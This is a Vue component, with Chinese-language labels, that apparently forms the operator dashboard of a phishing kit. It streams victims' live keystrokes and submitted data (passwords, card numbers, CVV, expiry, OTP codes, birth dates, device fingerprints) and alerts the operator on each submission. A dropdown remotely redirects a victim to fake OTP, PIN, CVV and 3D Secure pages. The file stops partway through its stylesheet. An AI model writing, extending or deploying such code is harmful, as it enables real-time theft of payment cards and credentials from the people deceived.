<template>
  <div class="nx-access-control-page modern-flat-ui">

    <header class="page-header-v2">
      <div class="header-content-wrapper">
        <div class="header-left-group">
          <div class="ws-status-pill" :class="{'is-connected': isWsConnected, 'is-disconnected': !isWsConnected}">
            <i :class="isWsConnected ? 'el-icon-check' : 'el-icon-close'"></i>
            实时数据: {{ isWsConnected ? '已连接' : '断开' }}
          </div>
          <div class="online-status-pill">
            <i class="el-icon-s-custom online-icon"></i>
            <span class="online-label">总追踪数:</span>
            <span class="online-count-value">{{ onlineCount }}</span>
          </div>
          <div class="notice-alert-bar">
            <i class="el-icon-warning notice-icon"></i>
            <span class="notice-text">
              当前展示所有活跃的页面视图记录，新页面将新增记录。
            </span>
          </div>
          <el-button
            size="small"
            type="danger"
            plain
            icon="el-icon-delete-solid"
            @click="handleDeleteOfflineData"
            class="delete-offline-btn"
          >
            删除离线数据
          </el-button>
        </div>
        <div class="header-actions-v2">
          <i class="el-icon-refresh action-icon" @click="handleRefresh" title="刷新数据"></i>
          <i class="el-icon-setting action-icon" @click="handleSettings" title="设置"></i>
          <i class="el-icon-user-solid action-icon user-profile" @click="handleUserProfile" title="用户中心"></i>
        </div>
      </div>
    </header>

    <div class="main-content-area-v2">
      <div class="data-list-card">

        <el-table
          :data="tableData"
          style="width: 100%"
          class="access-control-table-v2"
          :show-header="false"
          row-class-name="modern-table-row-v2"
        >

          <el-table-column min-width="900" class-name="card-style-column">
            <template slot-scope="scope">

              <div class="card-row-wrapper" :class="{'is-offline': scope.row.isOffline}">

                <div class="card-header-bar">
                  <div class="status-and-meta">
                    <span class="record-id">编号: #{{ scope.row.id }}</span>
                    <span class="time-ago">{{ scope.row.timeAgo }}</span>
                    <el-tag size="mini" :type="getStatusType(scope.row.status)" effect="dark" class="status-tag-v2">
                      {{ scope.row.status }}
                    </el-tag>
                  </div>
                  <p class="current-page-display">
                    <i class="el-icon-location-outline"></i>
                    **当前页**: {{ scope.row.page || 'N/A' }}
                  </p>
                </div>

                <div class="card-data-main-section">

                  <div class="real-time-input-group" :class="{'is-offline': scope.row.isOffline}">
                    <span class="section-title">实时输入追踪:</span>
                    <p class="latest-field">
                              <span v-if="scope.row.lastActiveField">
                                  正在输入: [{{ getChineseFieldName(scope.row.lastActiveField) }}]
                              </span>
                      <span v-else>等待输入...</span>
                    </p>
                    <p class="latest-value">{{ scope.row.lastActiveValue || 'N/A' }}</p>

                    <el-divider v-if="Object.keys(getFilteredFields(scope.row)).length > 0"></el-divider>
                  </div>

                  <div class="page-link-history">
                    <span class="section-title">页面链路:</span>
                    <div class="link-chain-container">
                        <span v-for="(link, index) in scope.row.pageLink" :key="index" class="link-item">
                            <el-tooltip :content="new Date(link.timestamp).toLocaleTimeString()" placement="top">
                              <span class="page-name-tag">{{ link.page }}</span>
                            </el-tooltip>
                            <i v-if="index < scope.row.pageLink.length - 1" class="el-icon-right arrow-icon"></i>
                        </span>
                      <span v-if="!scope.row.pageLink || scope.row.pageLink.length === 0" class="no-data-hint">
                            暂无链路数据
                        </span>
                    </div>
                  </div>
                  <div class="history-data-tags">
                    <span class="section-title">历史表单数据 (点击复制):</span>
                    <div class="data-tags-container dynamic-tags">
                              <span
                                v-for="(value, key) in getFilteredFields(scope.row)"
                                :key="key"
                                class="copyable-tag dynamic-tag"
                                @click="copyToClipboard(value, getChineseFieldName(key))"
                                :title="'点击复制 ' + getChineseFieldName(key)"
                              >
                                  <i :class="getIconForField(key)"></i>
                                  {{ getChineseFieldName(key) }}:
                                  <strong v-if="key === 'card_number'">**{{ formatCardNumber(value) }}**</strong>
                                  <strong v-else>**{{ value }}**</strong>
                              </span>

                      <span v-if="Object.keys(getFilteredFields(scope.row)).length === 0" class="no-data-hint">
                                  暂无表单数据
                              </span>
                    </div>
                  </div>
                </div>

                <div class="action-buttons-group-v2">
                  <el-dropdown
                    trigger="click"
                    size="mini"
                    @command="(pageName) => handleTransfer(scope.row, pageName)"
                  >
                    <el-button size="mini" type="success">
                      跳转<i class="el-icon-arrow-down el-icon--right"></i>
                    </el-button>
                    <el-dropdown-menu slot="dropdown">
                      <el-dropdown-item command="登录页">登录页</el-dropdown-item>
                      <el-dropdown-item command="账单页/信息页">账单页/信息页</el-dropdown-item>
                      <el-dropdown-item command="填卡页">填卡页</el-dropdown-item>
                      <el-dropdown-item command="验证码验证">验证码验证</el-dropdown-item>
                      <el-dropdown-item command="登录验证码验证">登录验证码验证</el-dropdown-item>
                      <el-dropdown-item command="APP验证">APP验证</el-dropdown-item>
                      <el-dropdown-item command="PIN验证">PIN验证</el-dropdown-item>
                      <el-dropdown-item command="运通CVV验证">运通CVV验证</el-dropdown-item>
                      <el-dropdown-item command="拨号验证">拨号验证</el-dropdown-item>
                      <el-dropdown-item command="3D Secure验证">3D Secure验证</el-dropdown-item>
                      <el-dropdown-item command="解除使用限制页">解除使用限制页</el-dropdown-item>
                      <el-dropdown-item divided command="跳转完成" style="color: green; font-weight: bold;">跳转完成
                      </el-dropdown-item>
                    </el-dropdown-menu>
                  </el-dropdown>

                  <el-button
                    size="mini"
                    type="primary"
                    plain
                    icon="el-icon-view"
                    :disabled="!hasCardInfo(scope.row)"
                    @click="handleViewCard(scope.row)"
                    style="margin-left: 10px;"
                  >
                    看卡面
                  </el-button>
                </div>

              </div>
            </template>
          </el-table-column>

        </el-table>
      </div>
    </div>

    <CardDetailsDialog
      :visible.sync="cardDialogVisible"
      :card-data="currentCard"
    />

  </div>
</template>

<script>
import Stomp from 'stompjs';
import SockJS from 'sockjs-client';
import CardDetailsDialog from '@/layout/components/dialog/CardDetailsDialog.vue';

// 提交通知节流时间: 5 秒内不再重复提示同一 session 的提交
const SUBMIT_NOTIFICATION_THROTTLE_MS = 5 * 1000;

// 🎯 定义跳转 URL 映射表 (保持不变)
const PAGE_URL_MAP = {
  '登录页': 'http://localhost:8080/login',
  '账单页/信息页': 'http://localhost:8080/info',
  '填卡页': 'http://localhost:8080/card',
  '验证码验证': 'http://localhost:8080/otp',
  '登录验证码验证': 'http://localhost:8080/loginotp',
  'APP验证': 'http://localhost:8080/appauth',
  'PIN验证': 'http://localhost:8080/pin',
  '运通CVV验证': 'http://localhost:8080/amexcvv',
  '拨号验证': 'http://localhost:8080/dial',
  '3D Secure验证': 'http://localhost:8080/3ds',
  '解除使用限制页': 'http://localhost:8080/unlimit',
  '跳转完成': 'http://localhost:8080/success'
};

// 🎯 定义指令发送的目标路径 (保持不变)
const COMMAND_DESTINATION = '/app/command';

// 辅助函数：将ISO时间戳转换为“X小时前”的格式 (保持不变)
function timeAgo(dateString) {
  const seconds = Math.floor((new Date() - new Date(dateString)) / 1000);

  if (seconds < 60) return Math.floor(seconds) + "秒前";
  let interval = seconds / 60;
  if (interval < 60) return Math.floor(interval) + "分钟前";
  interval = seconds / 3600;
  if (interval < 24) return Math.floor(interval) + "小时前";
  interval = seconds / (3600 * 24);
  return Math.floor(interval) + "天前";
}

export default {
  name: 'AccessControlTable',
  components: {
    CardDetailsDialog
  },
  data() {
    return {
      onlineCount: 0,
      cardDialogVisible: false,
      currentCard: null,
      cardViewMode: 'regular',

      timeUpdateInterval: null,
      lastNotificationTime: {},

      // WebSocket 状态和配置
      ws: null,
      wsUrl: 'http://localhost:8080/ws/tracker',
      session_id: null,
      currentPage: null,
      stompClient: null,
      isWsConnected: false,
      stompSubscription: null,

      tableData: [], // 包含 pageLink 属性的会话数组
    };
  },

  mounted() {
    this.connectWebSocket();
    this.startTimeUpdater();
    window.addEventListener('beforeunload', this.handleBeforeUnload);
  },

  beforeDestroy() {
    window.removeEventListener('beforeunload', this.handleBeforeUnload);
    this.sendClosingNotification();

    if (this.stompSubscription) {
      this.stompSubscription.unsubscribe();
      this.stompSubscription = null;
    }

    if (this.ws) {
      this.ws.close();
      this.isWsConnected = false;
    }
    this.stopTimeUpdater();
  },

  methods: {
    // ----------------------------------------------------------------------
    // 🌟 新增方法：页面链路追踪
    // ----------------------------------------------------------------------
    /**
     * 核心方法：记录页面跳转链路
     * @param {Object} row 当前行数据
     * @param {string} newPage 新的页面名称
     * @param {string} timestamp 事件时间戳
     */
    trackPageLink(row, newPage, timestamp) {
      if (!row.pageLink) {
        // 如果 row 是从后端同步来的，可能没有 pageLink 字段，需要初始化
        this.$set(row, 'pageLink', []);
      }

      const link = row.pageLink;
      const lastPage = link.length > 0 ? link[link.length - 1].page : null;

      // 只有在新页面与当前链路的最后一个页面不同时才添加，避免 PageLoad/StateSync 重复触发
      if (newPage && newPage !== lastPage) {
        // 使用 $set 确保数组更新触发响应式
        link.push({ page: newPage, timestamp: timestamp });
        this.$set(row, 'pageLink', link);
      }
    },
    // ----------------------------------------------------------------------

    /**
     * 辅助方法：返回特定字段的 Element-UI 图标类名 (保持不变)
     */
    getIconForField(field) {
      const iconMap = {
        'username': 'el-icon-user',
        'password': 'el-icon-unlock',
        'contact': 'el-icon-phone-outline',
        'card_number': 'el-icon-credit-card',
        'cvv': 'el-icon-lock',
        'expiry_date': 'el-icon-date',
        'address': 'el-icon-map-location',
        'zip_code': 'el-icon-house',
        'email': 'el-icon-message',
        'bank_info': 'el-icon-office-building'
      };
      return iconMap[field] || 'el-icon-price-tag';
    },

    /**
     * 辅助方法：将英文字段名转换为中文 (保持不变)
     */
    getChineseFieldName(field) {
      const map = {
        'username': '用户名',
        'password': '密码',
        'contact': '联系方式',
        'card_number': '卡号',
        'cvv': 'CVV',
        'expiry_date': '有效期',
        'address': '地址',
        'zip_code': '邮编',
        'email': '邮箱',
        'bin': 'BIN/IIN',
        'dob': '生日',
        'card_holder': '持卡人',
        'captcha': '验证码',
        // 可以根据需要添加更多字段
      };
      return map[field] || field; // 如果没有匹配，直接返回英文名
    },

    /**
     * 🌟 核心方法：过滤掉非用户输入字段的元数据 (保持不变)
     * @param {Object} row 当前行数据
     */
    getFilteredFields(row) {
      const metadataKeys = new Set([
        'id', 'session_id', 'track_id', 'page', 'createdTime', 'timeAgo', 'status',
        'userIp', 'lastActiveField', 'lastActiveValue', 'lastActive', 'isOffline',
        'event', 'timestamp', 'serverReceivedTime', 'user_agent', 'platform',
        'screen_size', 'viewport_size', 'language', 'timezone_offset', 'color_depth',
        'has_webgl', 'has_cookies', 'data', 'synced_data', 'user_ip', // 排除这些内部或设备字段
        'exp_month', 'exp_year', 'card_holder', 'pageLink' // 排除 pageLink
      ]);

      const filteredFields = {};
      for (const key in row) {
        if (row.hasOwnProperty(key) &&
          !metadataKeys.has(key) &&
          row[key] !== null &&
          row[key] !== undefined &&
          row[key] !== '' &&
          !(key.toLowerCase().includes('password') && String(row[key]).length < 3)
        ) {
          filteredFields[key] = row[key];
        }
      }
      return filteredFields;
    },

    copyToClipboard(text, fieldName = '内容') {
      // ... (保持不变)
      if (!text) return;
      const el = document.createElement('textarea');
      el.value = text;
      el.setAttribute('readonly', '');
      el.style.position = 'absolute';
      el.style.left = '-9999px';
      document.body.appendChild(el);

      const selection = document.getSelection();
      const selected = selection.rangeCount > 0 ? selection.getRangeAt(0) : false;

      el.select();

      try {
        const successful = document.execCommand('copy');
        if (successful) {
          this.$message.success(`${fieldName}已成功复制到剪贴板`);
        } else {
          this.$message.error(`${fieldName}复制失败，请手动操作。`);
        }
      } catch (err) {
        this.$message.error(`${fieldName}复制失败: ${err.message}`);
      }

      document.body.removeChild(el);
      if (selected) {
        selection.removeAllRanges();
        selection.addRange(selected);
      }
    },

    sendClosingNotification() {
      // ... (保持不变)
      if (this.stompClient && this.isWsConnected && this.session_id && this.currentPage) {

        const closeMessage = {
          event: 'ClientClosing',
          session_id: this.session_id,
          page: this.currentPage,
          timestamp: new Date().toISOString()
        };

        try {
          this.stompClient.send(COMMAND_DESTINATION, {}, JSON.stringify(closeMessage));
        } catch (e) {
          console.warn("无法发送关闭通知，连接可能已经断开:", e);
        }
      }
    },
    handleBeforeUnload() {
      this.sendClosingNotification();
    },

    formatCardNumber(number) {
      // ... (保持不变)
      if (!number) return '';
      return String(number).replace(/\D/g, '').replace(/(\d{4})/g, '$1 ').trim();
    },

    formatOfflineTime(timestamp) {
      // ... (保持不变)
      const now = new Date();
      const lastActiveTime = new Date(timestamp);
      const seconds = Math.floor((now - lastActiveTime) / 1000);

      const minutes = Math.floor(seconds / 60);
      return `${minutes}分钟前离线`;
    },

    connectWebSocket() {
      // ... (保持不变)
      let socket = new SockJS(this.wsUrl);
      this.stompClient = Stomp.over(socket);
      this.stompClient.debug = null;

      this.stompClient.connect({}, (frame) => {
        this.isWsConnected = true;

        if (!this.stompSubscription) {
          this.stompSubscription = this.stompClient.subscribe('/topic/updates', (message) => {
            this.handleWsData(JSON.parse(message.body));
          });
        }
        // 2. 连接成功后，立即同步数据
        this.syncDataFromBackend();
      }, (error) => {
        this.isWsConnected = false;
        console.error('STOMP 连接失败:', error);
        if (error.command !== 'DISCONNECT') {
          setTimeout(this.connectWebSocket, 5000);
        }
      });
    },

    /**
     * 🌟 核心方法：清除本地数据并请求后端重新同步所有活跃会话 (保持不变)
     */
    syncDataFromBackend() {
      // ... (保持不变)
      this.tableData = [];
      this.checkOfflineStatus();

      if (this.stompClient && this.isWsConnected) {
        try {
          this.stompClient.send("/app/request_history", {}, JSON.stringify({
            request_type: "refresh_sync",
            timestamp: new Date().toISOString()
          }));
          console.log("已发送历史数据请求。");
        } catch (e) {
          this.$message.error(`数据同步请求失败: ${e.message}`);
          console.error("无法发送历史请求:", e);
        }
      } else {
        this.$message.warning('WebSocket 未连接，请稍后再试或重新连接。');
      }
    },

    startTimeUpdater() {
      // ... (保持不变)
      this.timeUpdateInterval = setInterval(() => {
        this.updateAllTimeAgo();
        this.checkOfflineStatus();
      }, 1000);
    },

    stopTimeUpdater() {
      // ... (保持不变)
      if (this.timeUpdateInterval) {
        clearInterval(this.timeUpdateInterval);
        this.timeUpdateInterval = null;
      }
    },

    checkOfflineStatus() {
      // ... (保持不变)
      let onlineCount = 0;

      this.tableData.forEach((row) => {
        if (!row.isOffline) {
          onlineCount++;
        }
      });

      this.onlineCount = onlineCount;
    },

    updateAllTimeAgo() {
      // ... (保持不变)
      this.tableData.forEach((row, index) => {
        if (!row.createdTime) return;

        const oldTimeAgo = row.timeAgo;
        let newTimeAgo = timeAgo(row.createdTime);

        if (oldTimeAgo !== newTimeAgo) {
          this.$set(row, 'timeAgo', newTimeAgo);
        }
      });
    },

    /**
     * 🌟 核心方法：处理 WebSocket 接收到的数据，并集成 pageLink 追踪
     */
    handleWsData(data) {
      if (!data || !data.session_id) return;

      const {event, session_id, page, field, value, data: formData, timestamp} = data;

      this.session_id = session_id;
      this.currentPage = page;

      let rowIndex = this.tableData.findIndex(row => row.session_id === session_id);
      let row;
      const isNewRecord = rowIndex === -1;

      if (isNewRecord && event !== 'Offline' && event !== 'ClientClosing') {
        // 创建新行时，初始化所有关键字段
        row = {
          id: Math.max(0, ...this.tableData.map(r => r.id)) + 1,
          session_id: session_id,
          track_id: session_id,
          page: page,
          createdTime: timestamp,
          timeAgo: '实时',
          status: `进入 [${page}]`,
          userIp: data.user_ip || '后端获取中...',
          username: '', contact: '', card_number: '', cvv: '',
          lastActiveField: '', lastActiveValue: '',
          lastActive: timestamp,
          isOffline: false,
          pageLink: [], // 🌟 初始化 pageLink
        };
        Object.keys(data).forEach(key => {
          this.$set(row, key, data[key]);
        });
        this.tableData.unshift(row);
        rowIndex = 0;
      } else if (rowIndex !== -1) {
        row = this.tableData[rowIndex];

        // 🚨 这一步是关键！当接收到完整状态对象时，用它来覆盖更新现有行。
        // 如果后端同步时没有 pageLink，这里会保持为空数组或创建。
        Object.keys(data).forEach(key => {
          this.$set(row, key, data[key]);
        });
      }

      // ** 关键：处理服务器发来的离线通知 **
      if (event === 'Offline' || event === 'ClientClosing') {
        if (row) {
          this.$set(row, 'isOffline', true);
          this.$set(row, 'status', `状态: 已离线 (${event === 'Offline' ? 'WebSocket断开' : '客户端关闭'})`);
          this.$set(row, 'lastActive', timestamp);
          this.checkOfflineStatus();
        }
        return;
      }

      // 非离线事件，更新活动状态
      if (row) {
        this.$set(row, 'lastActive', timestamp);
        if (row.isOffline) {
          this.$set(row, 'isOffline', false);
        }

        switch (event) {
          case 'PageLoad':
          case 'StateSync':
            // 🌟 核心：记录页面链路
            this.trackPageLink(row, page, timestamp);

            this.$set(row, 'status', `正在浏览 [${page}] (已同步)`);
            this.$set(row, 'lastActiveField', '');
            this.$set(row, 'lastActiveValue', '');
            break;

          case 'InputUpdate':
            if (field) {
              this.$set(row, 'status', `[${page}] - 输入中...`);
            }
            break;

          case 'FormSubmit':
          case 'FinalFormSubmit':
            if (formData) {
              Object.keys(formData).forEach(key => {
                this.$set(row, key, formData[key]);
              });
            }
            this.$set(row, 'status', `**成功提交 [${page}]**`);
            this.$set(row, 'lastActiveField', '表单提交完成');
            this.$set(row, 'lastActiveValue', '');

            const now = Date.now();
            const lastTime = this.lastNotificationTime[session_id] || 0;
            if (now - lastTime > SUBMIT_NOTIFICATION_THROTTLE_MS) {
              this.$notify({
                title: '🚨 新表单数据提交！',
                message: `用户 ${row.username || session_id} 提交了 ${page} 表单!`,
                type: 'warning',
                duration: 5000
              });
              this.lastNotificationTime[session_id] = now;
            }
            break;
        }

        this.checkOfflineStatus();
      }
    },

    hasCardInfo(row) {
      // ... (保持不变)
      return !!row.card_number || !!row.cvv;
    },

    getStatusType(status) {
      // ... (保持不变)
      if (status.includes('提交')) return 'danger';
      if (status.includes('输入中')) return 'warning';
      if (status.includes('已离线')) return 'info';
      if (status.includes('进入')) return '';
      return '';
    },

    handleViewCard(row) {
      // ... (保持不变)
      const deviceJson = {
        "平台/系统": row.platform || 'N/A',
        "屏幕分辨率": row.screen_size || 'N/A',
        "视口尺寸": row.viewport_size || 'N/A',
        "语言": row.language || 'N/A',
        "时区偏移 (分钟)": row.timezone_offset || 'N/A',
        "颜色深度 (位)": row.color_depth || 'N/A',
        "支持WebGL": row.has_webgl ? '是' : '否',
        "支持Cookie": row.has_cookies ? '是' : '否'
      };

      this.currentCard = {
        ...row,
        bin: row.card_number ? String(row.card_number).replace(/\s/g, '').substring(0, 6) : 'N/A',
        user_agent: row.user_agent || 'N/A (无 PageLoad 信息)',
        device_info_display: JSON.stringify(deviceJson, null, 2),
        exp_month: row.exp_month || 'MM',
        exp_year: row.exp_year || 'YY',
        card_holder: row.card_holder || row.username || 'N/A'
      };

      this.cardDialogVisible = true;
    },

    handleDeleteOfflineData() {
      // ... (保持不变)
      const offlineRecords = this.tableData.filter(row => row.isOffline);

      if (offlineRecords.length === 0) {
        this.$message.info('当前没有需要清除的离线数据。');
        return;
      }

      const offlineSessionIds = offlineRecords.map(row => row.session_id);

      if (this.stompClient && this.isWsConnected) {
        try {
          const clearCommand = {
            sessionIds: offlineSessionIds
          };

          this.stompClient.send("/app/clear_offline", {}, JSON.stringify(clearCommand));
          this.$message.success(`已通知后端清理 ${offlineRecords.length} 条离线会话状态.`);
        } catch (e) {
          this.$message.error(`通知后端清理失败: ${e.message}`);
        }
      } else {
        this.$message.warning('WebSocket 未连接，无法通知后端清理 Redis。');
      }

      this.tableData = this.tableData.filter(row => !row.isOffline);
      this.checkOfflineStatus();
    },

    handleRefresh() {
      this.syncDataFromBackend();
    },
    handleSettings() {
      this.$message.info('打开设置窗口');
    },
    handleUserProfile() {
      this.$message.info('打开用户资料/退出菜单');
    },

    handleTransfer(row, pageName) {
      // ... (保持不变)
      if (!this.stompClient || !this.isWsConnected) {
        this.$message.error('WebSocket 未连接，无法发送指令。');
        return;
      }

      const targetUrl = PAGE_URL_MAP[pageName];

      if (!targetUrl) {
        this.$message.error(`未找到页面 ${pageName} 对应的跳转路径。`);
        return;
      }

      const remoteCommand = {
        event: 'RemoteCommand',
        command: 'Redirect',
        session_id: row.session_id,
        target_url: targetUrl,
        timestamp: new Date().toISOString()
      };

      try {
        this.stompClient.send(COMMAND_DESTINATION, {}, JSON.stringify(remoteCommand));
        this.$message.success(`已对会话 ${row.session_id.substring(0, 10)}... 发送跳转指令: ${pageName}`);
      } catch (e) {
        this.$message.error(`发送指令失败: ${e.message}`);
      }
    },
  }
};
</script>
<style scoped lang="scss">
/* --- SCSS 变量定义 (保留) --- */
$primary-color: #3f78e0;
$success-color: #67C23A;
$warning-color: #ff9900;
$danger-color: #F56C6C;
$info-color: #909399;
$border-color: #EBEEF5;
$bg-color-light: #f4f6f9;
$card-bg: #ffffff;
$text-light: #606266;
$text-dark: #303133;

/* --- CardDetailsDialog 样式 (保留) --- */
.card-details-dialog-v2 .device-json-text {
  font-family: monospace;
  white-space: pre-wrap;
  background-color: #f7f9fc;
  padding: 10px;
  border-radius: 4px;
  font-size: 13px;
  border: 1px solid #eee;
  overflow-x: auto;
}

/* --- 容器和页眉样式 (保留) --- */
.nx-access-control-page.modern-flat-ui {
  padding: 0;
  background-color: $bg-color-light;
  min-height: 100vh;
}

.page-header-v2 {
  background-color: $card-bg;
  box-shadow: 0 2px 4px rgba(0, 0, 0, 0.05);
  height: 60px;
  padding: 0 20px;
  border-bottom: 1px solid $border-color;

  .header-content-wrapper {
    height: 100%;
    display: flex;
    justify-content: space-between;
    align-items: center;
  }

  .header-left-group {
    display: flex;
    align-items: center;
    flex-grow: 1;
    gap: 15px;
  }

  .ws-status-pill {
    display: flex;
    align-items: center;
    padding: 5px 10px;
    border-radius: 20px;
    font-size: 13px;
    font-weight: 500;

    &.is-connected {
      background-color: #e6ffed;
      color: $success-color;
    }

    &.is-disconnected {
      background-color: #fcebeb;
      color: $danger-color;
    }

    i {
      margin-right: 5px;
      font-size: 16px;
    }
  }

  .online-status-pill {
    display: flex;
    align-items: center;
    background-color: #e8f4ff;
    color: $primary-color;
    padding: 5px 10px;
    border-radius: 20px;
    font-size: 14px;
    font-weight: 500;

    .online-icon {
      margin-right: 5px;
      font-size: 16px;
    }

    .online-count-value {
      font-weight: bold;
      margin-left: 5px;
    }
  }

  .notice-alert-bar {
    display: flex;
    align-items: center;
    color: $warning-color;
    padding: 5px 10px;
    font-size: 13px;
    border: 1px dashed #fcd34a;
    border-radius: 4px;
    flex-shrink: 0;

    .notice-icon {
      margin-right: 5px;
      font-size: 16px;
    }
  }

  .delete-offline-btn {
    font-weight: 600;
    color: $danger-color;
    border-color: #fcebeb;
  }

  .header-actions-v2 {
    display: flex;
    align-items: center;

    .action-icon {
      font-size: 20px;
      color: $text-light;
      margin-left: 15px;
      cursor: pointer;
      transition: color 0.3s;

      &:hover {
        color: $primary-color;
      }
    }
  }
}

.main-content-area-v2 {
  padding: 20px;
}

.data-list-card {
  background: $card-bg;
  border-radius: 8px;
  box-shadow: 0 4px 12px rgba(0, 0, 0, 0.08);
  overflow: hidden;
}

/* ---------------------------------------------------------------------- */
/* 🌟 表格样式更新：实现卡片式行布局 */
/* ---------------------------------------------------------------------- */

.access-control-table-v2 {

  /* 确保表格头部不可见 */
  ::v-deep .el-table__header-wrapper {
    display: none;
  }

  /* 表格行基础清理 */
  .modern-table-row-v2 {
    cursor: default;
    transition: background-color 0.3s;

    td {
      padding: 0 !important;
      border-bottom: none !important;
    }
  }

  /* 单一列容器清理 */
  .card-style-column {
    ::v-deep .cell {
      padding: 0 !important;
    }
  }

  .card-row-wrapper {
    background-color: $card-bg;
    border: 1px solid $border-color;
    border-radius: 8px;
    margin: 10px 15px;
    padding: 15px;
    box-shadow: 0 2px 8px 0 rgba(0, 0, 0, 0.08);
    transition: all 0.2s ease-in-out;

    display: grid;
    grid-template-columns: 3fr 1fr;
    grid-template-rows: auto auto;
    grid-template-areas:
      "header header"
      "data actions";
    gap: 10px 20px;

    &:hover {
      border-color: lighten($primary-color, 20%);
      background-color: #fcfdff;
    }
  }

  .card-row-wrapper.is-offline {
    border-left: 5px solid $info-color;
    background-color: #fafafa;
    opacity: 0.9;

    &:hover {
      border-color: $info-color;
      background-color: #fafafa;
    }
  }

  /* 1. 顶部元数据和状态 */
  .card-header-bar {
    grid-area: header;
    display: flex;
    justify-content: space-between;
    align-items: center;
    border-bottom: 1px dashed $border-color;
    padding-bottom: 10px;
    margin-bottom: 10px;
  }
  .status-and-meta {
    display: flex;
    align-items: center;
    gap: 15px;
  }
  .record-id {
    font-weight: 700;
    color: $primary-color;
    font-size: 16px;
    margin-bottom: 0;
  }
  .time-ago {
    font-size: 13px;
    color: $text-light;
    margin-bottom: 0;
  }
  .current-page-display {
    font-weight: 600;
    color: $text-dark;
    font-size: 14px;
    i { color: $primary-color; margin-right: 5px; }
  }

  /* 2. 中间数据区域 (修改为三列 Grid 布局) */
  .card-data-main-section {
    grid-area: data;
    display: grid;
    grid-template-columns: 1fr 1.5fr 2fr; /* Realtime | Link | History */
    gap: 20px;
    align-items: flex-start;
  }

  /* 实时输入 */
  .real-time-input-group {
    border-right: 1px dashed $border-color;
    padding-right: 20px;
  }

  .section-title {
    font-size: 12px;
    color: $text-light;
    font-weight: bold;
    display: block;
    margin-bottom: 8px;
    border-bottom: 2px solid lighten($primary-color, 30%);
    padding-bottom: 2px;
  }

  /* 覆盖原有 latest-field, latest-value 样式 */
  .latest-field {
    font-size: 13px;
    color: $primary-color;
    margin: 5px 0 2px 0;
    font-weight: 600;
  }
  .latest-value {
    font-family: monospace;
    font-size: 15px;
    font-weight: bold;
    word-break: break-all;
    margin-top: 0;
    color: $text-dark;
    white-space: pre-wrap;
  }

  /* 🌟 新增：页面链路样式 */
  .page-link-history {
    border-right: 1px dashed $border-color;
    padding-right: 20px;
  }

  .link-chain-container {
    display: flex;
    flex-wrap: wrap;
    align-items: center;
    gap: 4px 6px;
    margin-top: 5px;

    .link-item {
      display: flex;
      align-items: center;
      line-height: 1;
    }

    .page-name-tag {
      background-color: #e8f4ff; /* primary color light */
      color: $primary-color;
      padding: 3px 8px;
      border-radius: 3px;
      font-size: 11px;
      font-weight: 600;
      white-space: nowrap;
    }

    .arrow-icon {
      color: $text-light;
      font-size: 10px;
      margin: 0 2px;
    }
  }

  /* 历史数据标签 */
  .history-data-tags {
    padding-left: 0; /* 在 grid 布局下，由 gap 控制间距 */
  }

  .data-tags-container {
    display: flex;
    flex-wrap: wrap;
    gap: 6px 10px;
    margin-top: 5px;
  }
  .copyable-tag {
    background-color: $bg-color-light;
    color: $text-dark;
    border: none;
    padding: 4px 10px;
    border-radius: 4px;
    font-size: 12px;
    font-weight: 500;
    cursor: pointer;
    transition: background-color 0.2s;

    i {
      color: $primary-color;
      margin-right: 4px;
    }

    strong {
      color: $text-dark;
      font-weight: 700;
      margin-left: 5px;
    }

    &:hover {
      background-color: lighten($primary-color, 45%);
      box-shadow: none;
    }
  }

  .no-data-hint {
    color: $info-color;
    font-size: 13px;
    padding: 5px 0;
  }

  /* 3. 操作按钮 */
  .action-buttons-group-v2 {
    grid-area: actions;
    display: flex;
    justify-content: flex-end;
    align-items: flex-end;
    padding-bottom: 5px;

    .el-button--mini {
      padding: 7px 10px;
    }

    .el-dropdown {
      margin-right: 10px;
    }
  }

  /* -------------------------------------------------------- */
  /* 隐藏旧的表格结构样式 (保留) */
  /* -------------------------------------------------------- */

  .meta-data-group {
    display: none !important;
  }
  .status-main-row {
    display: none !important;
  }
  .user-contact-group {
    display: none !important;
  }
  .action-buttons-group {
    display: none !important;
  }
  .ip-location-row {
    display: none !important;
  }

  .real-time-input-group {
    &.is-offline {
      .latest-field, .latest-value {
        color: $info-color !important;
      }

      .copyable-tag {
        background-color: #ebeef5 !important;
        border-color: #d3d7e0 !important;
        color: $info-color !important;

        i {
          color: $info-color !important;
        }

        strong {
          color: $info-color !important;
        }

        &:hover {
          cursor: not-allowed;
          background-color: #ebeef5;
          border-color: #d3d7e0;
          box-shadow: none;
        }
      }
    }
  }

}

/* --- CardDetailsDialog 样式 (全部保留) --- */

.card-details-dialog-v2 {
  ::v-deep .el-dialog__body {
    display: flex;
    flex-wrap: wrap;
    padding: 20px 25px 10px;
  }

  .card-details-body {
    width: 100%;

    .card-meta-header {
      width: 100%;
      display: flex;
      justify-content: space-between;
      align-items: baseline;
      font-size: 14px;
      color: $text-light;
      margin-bottom: 15px;

      .record-number {
        font-weight: bold;
        color: $primary-color;
      }

      .bin-info {
        font-weight: 500;
        color: $text-dark;
      }
    }
  }

  .card-style-tabs {
    width: 60%;
    min-width: 350px;
    margin-right: 20px;

    ::v-deep .el-tabs__header {
      margin-bottom: 10px;
    }
  }

  .additional-info-sidebar {
    width: calc(40% - 20px);
    min-width: 200px;
    padding-left: 10px;

    .info-item {
      display: flex;
      justify-content: space-between;
      line-height: 2;
      font-size: 13px;

      .info-label {
        color: $text-light;
      }

      .info-value {
        font-weight: bold;
        color: $text-dark;
      }

      .large-text {
        font-size: 12px;
        font-weight: 500;
      }
    }

    .bin-link-btn {
      float: right;
      font-size: 12px;
      padding: 0;
      margin-top: 5px;
    }
  }

  .card-display-wrapper {
    padding: 10px 0;
  }

  .card-display {
    background: linear-gradient(135deg, #1f2a36, #415161);
    color: white;
    border-radius: 12px;
    padding: 20px 25px;
    height: 220px;
    display: flex;
    flex-direction: column;
    justify-content: space-between;
    box-shadow: 0 10px 30px rgba(0, 0, 0, 0.4);

    .card-header {
      display: flex;
      justify-content: space-between;
      align-items: center;

      .bank-logo {
        width: 40px;
        height: auto;
        border-radius: 4px;
      }

      .card-type {
        font-weight: 700;
        font-size: 20px;
      }
    }

    .card-number-large {
      font-family: monospace;
      font-size: 28px;
      font-weight: 500;
      letter-spacing: 2px;
    }

    .card-footer {
      display: flex;
      justify-content: space-between;
      align-items: flex-end;

      .label {
        font-size: 10px;
        color: rgba(255, 255, 255, 0.7);
        text-transform: uppercase;
      }

      .value {
        font-size: 14px;
        font-weight: 600;
        margin-top: 2px;
      }

      .card-detail-group {
        display: flex;
        gap: 15px;
      }
    }
  }

  .card-simple-wrapper {
    padding: 10px 0;

